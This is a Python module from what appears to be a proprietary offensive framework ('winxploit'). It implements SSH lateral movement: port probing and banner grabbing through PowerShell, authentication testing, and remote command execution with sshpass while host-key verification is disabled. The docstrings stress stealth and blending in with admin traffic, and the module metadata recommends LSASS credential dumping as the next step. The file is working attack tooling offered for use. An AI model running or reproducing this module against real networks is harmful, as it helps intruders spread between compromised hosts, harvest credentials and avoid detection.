"""
winxploit.modules.lateral.ssh_lateral - SSH-Based Lateral Movement
====================================================================

Implements lateral movement via SSH (Secure Shell).  Targets Windows
hosts running OpenSSH Server (available since Windows 10 1809 and
Windows Server 2019) as well as third-party SSH servers.

**Mechanism**: The module connects to the remote SSH service using
password authentication or public key authentication, executes the
supplied command, and optionally establishes an interactive shell.
SSH provides a fully encrypted channel, making it one of the
stealthiest lateral movement options.

OPSEC considerations:
    - **LOW**: SSH is a legitimate, encrypted administration protocol.
    - All traffic is encrypted (no plaintext inspection possible).
    - SSH connections are logged in the OpenSSH operational log
      and Windows Security Event Log (logon Event ID 4624 type 10).
    - No Windows-specific artifacts (no services, no WMI, no DCOM).
    - Key-based authentication leaves no credential material on the wire.

Prerequisites:
    - SSH server running on the target (port 22 by default).
    - Valid credentials (password or SSH private key).
    - User account must have remote login rights.

MITRE ATT&CK:
    - T1021.004 (Remote Services: SSH)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
    SessionInfo,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_SSH_PORT = 22

# SSH command templates
#
# NOTE: Password authentication via SSH requires ``sshpass`` for non-interactive
# use.  The plain ``ssh`` command with ``-o BatchMode=no`` does not actually
# supply the password -- it only allows the password prompt to appear, which
# hangs in a non-interactive context.  If ``sshpass`` is not available, password
# auth will fail and the module will suggest key-based authentication instead.

_SSH_SSHPASS_CMD = (
    "sshpass -p '{password}' ssh -o StrictHostKeyChecking=no "
    '-o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 '
    '-p {port} {username}@{host} "{command}"'
)

_SSH_EXEC_CMD = (
    'ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null '
    '-o ConnectTimeout=10 -p {port} {auth_args} {username}@{host} "{command}"'
)

_SSH_KEY_AUTH = '-i "{key_file}"'
_SSH_PORT_TEST = (
    'powershell.exe -NoProfile -Command "'
    "$t = New-Object Net.Sockets.TcpClient; "
    "try {{ $t.Connect('{host}', {port}); "
    "Write-Output 'OPEN'; $t.Close() }} "
    "catch {{ Write-Output 'CLOSED' }}"
    '"'
)


class SSHLateralModule(BaseModule):
    """SSH-based lateral movement targeting Windows OpenSSH or Unix hosts.

    This module provides lateral movement through SSH, one of the lowest-noise
    options available:

    1. Connect to the target's SSH service.
    2. Authenticate via password or public key.
    3. Execute the supplied command.
    4. Collect and return output.
    5. Optionally establish an interactive shell session.

    SSH is the preferred lateral movement method when targeting hosts with
    OpenSSH enabled, as it is fully encrypted and blends in with normal
    administrative traffic.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/ssh"
    description = (
        "SSH-based lateral movement -- encrypted, low-noise remote "
        "execution via OpenSSH or compatible SSH servers"
    )
    authors = [
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1021/004/",
        "https://docs.microsoft.com/en-us/windows-server/administration/openssh/openssh_overview",
    ]
    mitre_attack = ["T1021.004"]
    target_os = ["Windows", "Linux"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.REMOTE_SSH
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "SSH connection log (OpenSSH operational log)",
        "Logon event (Event ID 4624 type 10)",
        "Encrypted network traffic on SSH port",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="SSH port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_SSH_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="SSH username",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="SSH password",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="KEY_FILE",
            description="Path to SSH private key file",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami && hostname",
        )
        self.register_option(
            name="INTERACTIVE",
            description="Establish an interactive SSH shell session",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SSH connectivity and authentication.

        Probes:
        1. TCP connectivity to the SSH port.
        2. SSH banner grab to confirm the service.
        3. Authentication test.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        key_file = self.get_option("KEY_FILE")

        if not password and not key_file:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or KEY_FILE provided for authentication"
            )

        try:
            # Step 1: Port check
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=f"SSH port {port} is not reachable on {rhost}"
                )

            # Step 2: Banner grab
            banner = await self._grab_banner(session, rhost, port)
            if banner and "ssh" not in banner.lower():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.4,
                    details=(
                        f"Port {port} is open but banner does not "
                        f"indicate SSH: {banner}"
                    ),
                )

            # Step 3: Authentication test
            auth_ok = await self._test_auth(
                session, rhost, port, username, password, key_file
            )

            if auth_ok:
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        f"SSH service accessible and authentication "
                        f"successful as {username} on {rhost}:{port}"
                        f"{' -- ' + banner.strip() if banner else ''}"
                    ),
                )

            return CheckResult(
                vulnerable=True,
                confidence=0.5,
                details=(
                    f"SSH service is running on {rhost}:{port} but "
                    f"authentication failed for user {username}"
                    f"{' -- ' + banner.strip() if banner else ''}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute a command on the remote host via SSH.

        Execution flow:
        1. Validate options and determine authentication method.
        2. Connect to the SSH service.
        3. Execute the command.
        4. Collect and return output.
        5. Optionally establish an interactive session.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []
        sessions_opened: list[SessionInfo] = []

        output_lines.append("=" * 70)
        output_lines.append("  SSH -- Secure Shell Lateral Movement")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        key_file = self.get_option("KEY_FILE")
        command = self.get_option("COMMAND")
        interactive = self.get_option("INTERACTIVE")

        if not password and not key_file:
            return ModuleResult.failure(
                error="Either PASSWORD or KEY_FILE must be provided"
            )

        # Sanitize user-supplied inputs to prevent command injection
        try:
            command = sanitize_command_arg(command)
            if password:
                password = sanitize_command_arg(password)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        auth_method = "key" if key_file else "password"

        try:
            # -- Step 1: Display configuration ---------------------------------
            output_lines.append(f"[*] Target: {rhost}:{port}")
            output_lines.append(f"[*] Username: {username}")
            output_lines.append(f"[*] Auth method: {auth_method}")
            if key_file:
                output_lines.append(f"[*] Key file: {key_file}")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            # -- Step 2: Test connectivity -------------------------------------
            output_lines.append("[*] Testing SSH connectivity ...")

            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return ModuleResult.failure(
                    error=f"SSH port {port} is not reachable on {rhost}",
                    output="\n".join(output_lines),
                )

            banner = await self._grab_banner(session, rhost, port)
            if banner:
                output_lines.append(f"[+] SSH banner: {banner.strip()}")
            else:
                output_lines.append(f"[+] SSH port {port} is accessible")

            output_lines.append("")

            # -- Step 3: Execute command ----------------------------------------
            output_lines.append("[*] Executing command via SSH ...")

            exec_result = await self._ssh_execute(
                session, rhost, port, username, password, key_file, command
            )

            if not exec_result["success"]:
                return ModuleResult.failure(
                    error=f"SSH execution failed: {exec_result['error']}",
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Command executed successfully")
            output_lines.append("")

            cmd_output = exec_result.get("output", "")
            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append("[*] No output returned")

            output_lines.append("")

            # -- Step 4: Interactive session ------------------------------------
            if interactive:
                sessions_opened.append(
                    SessionInfo(
                        session_id=f"ssh_{rhost}_{port}",
                        host=rhost,
                        transport="ssh",
                        user_context=username,
                        integrity_level="Medium",
                    )
                )
                output_lines.append(
                    f"[+] Interactive SSH session registered for "
                    f"{username}@{rhost}:{port}"
                )

            # Record artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"SSH connection to {rhost}:{port}",
                    action=ArtifactAction.CREATED,
                    description=(
                        f"SSH connection to {rhost}:{port} as {username} "
                        f"via {auth_method} authentication"
                    ),
                )
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SSH execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  SSH COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "username": username,
                "auth_method": auth_method,
                "command": command,
                "interactive": interactive,
                "command_output": cmd_output if cmd_output else "",
                "banner": banner.strip() if banner else "",
            },
            artifacts_created=artifacts,
            sessions_opened=sessions_opened,
            mitre_techniques_used=["T1021.004"],
            next_recommended=[
                "recon/profiler",
                "harvest/lsass/minidump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _grab_banner(
        self, session: Any, host: str, port: int
    ) -> str:
        """Grab the SSH banner from the target.

        Returns:
            The SSH banner string, or empty string on failure.
        """
        try:
            cmd = (
                f'powershell.exe -NoProfile -Command "'
                f"$t = New-Object Net.Sockets.TcpClient; "
                f"$t.Connect('{host}', {port}); "
                f"$s = $t.GetStream(); "
                f"$r = New-Object System.IO.StreamReader($s); "
                f"$banner = $r.ReadLine(); "
                f"$t.Close(); "
                f"Write-Output $banner"
                f'"'
            )
            stdout, _, rc = await self._exec(session, cmd)
            return stdout.strip() if rc == 0 and stdout else ""
        except Exception:
            return ""

    async def _test_auth(
        self,
        session: Any,
        host: str,
        port: int,
        username: str,
        password: str | None,
        key_file: str | None,
    ) -> bool:
        """Test SSH authentication by executing a simple command."""
        try:
            if key_file:
                auth_args = _SSH_KEY_AUTH.format(key_file=key_file)
                cmd = _SSH_EXEC_CMD.format(
                    port=port, auth_args=auth_args,
                    username=username, host=host,
                    command="echo SSH_AUTH_OK",
                )
            elif password:
                # Use sshpass for non-interactive password auth
                has_sshpass = await self._check_sshpass(session)
                if not has_sshpass:
                    return False
                safe_pwd = password.replace("'", "'\\''")
                cmd = _SSH_SSHPASS_CMD.format(
                    password=safe_pwd, port=port,
                    username=username, host=host,
                    command="echo SSH_AUTH_OK",
                )
            else:
                return False

            stdout, _, rc = await self._exec(session, cmd)
            return rc == 0 and "SSH_AUTH_OK" in (stdout or "")
        except Exception:
            return False

    async def _check_sshpass(self, session: Any) -> bool:
        """Check if sshpass is available on the system."""
        try:
            stdout, _, rc = await self._exec(session, "which sshpass 2>/dev/null")
            return rc == 0 and bool(stdout.strip())
        except Exception:
            return False

    async def _ssh_execute(
        self,
        session: Any,
        host: str,
        port: int,
        username: str,
        password: str | None,
        key_file: str | None,
        command: str,
    ) -> dict[str, Any]:
        """Execute a command via SSH.

        For key-based auth, uses ``ssh -i <key>``.
        For password auth, uses ``sshpass`` for non-interactive password
        delivery.  If ``sshpass`` is not available, returns an error
        suggesting key-based auth.

        Returns:
            dict with ``success`` (bool), ``error`` (str), ``output`` (str).
        """
        try:
            if key_file:
                auth_args = _SSH_KEY_AUTH.format(key_file=key_file)
                ssh_cmd = _SSH_EXEC_CMD.format(
                    port=port, auth_args=auth_args,
                    username=username, host=host,
                    command=command,
                )
            elif password:
                # Password auth requires sshpass for non-interactive use
                has_sshpass = await self._check_sshpass(session)
                if not has_sshpass:
                    return {
                        "success": False,
                        "error": (
                            "Password auth requires 'sshpass' but it is "
                            "not installed. Install it with "
                            "'apt install sshpass' or use key-based auth "
                            "(set KEY_FILE instead of PASSWORD)."
                        ),
                        "output": "",
                    }
                safe_pwd = password.replace("'", "'\\''")
                ssh_cmd = _SSH_SSHPASS_CMD.format(
                    password=safe_pwd, port=port,
                    username=username, host=host,
                    command=command,
                )
            else:
                return {
                    "success": False,
                    "error": "No authentication method available",
                    "output": "",
                }

            stdout, stderr, rc = await self._exec(session, ssh_cmd)

            if rc != 0:
                # Some commands return non-zero but still produce output
                if stdout and not stderr:
                    return {
                        "success": True,
                        "error": "",
                        "output": stdout.strip(),
                    }
                error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
                return {"success": False, "error": error_msg, "output": ""}

            return {
                "success": True,
                "error": "",
                "output": stdout.strip() if stdout else "",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "output": ""}
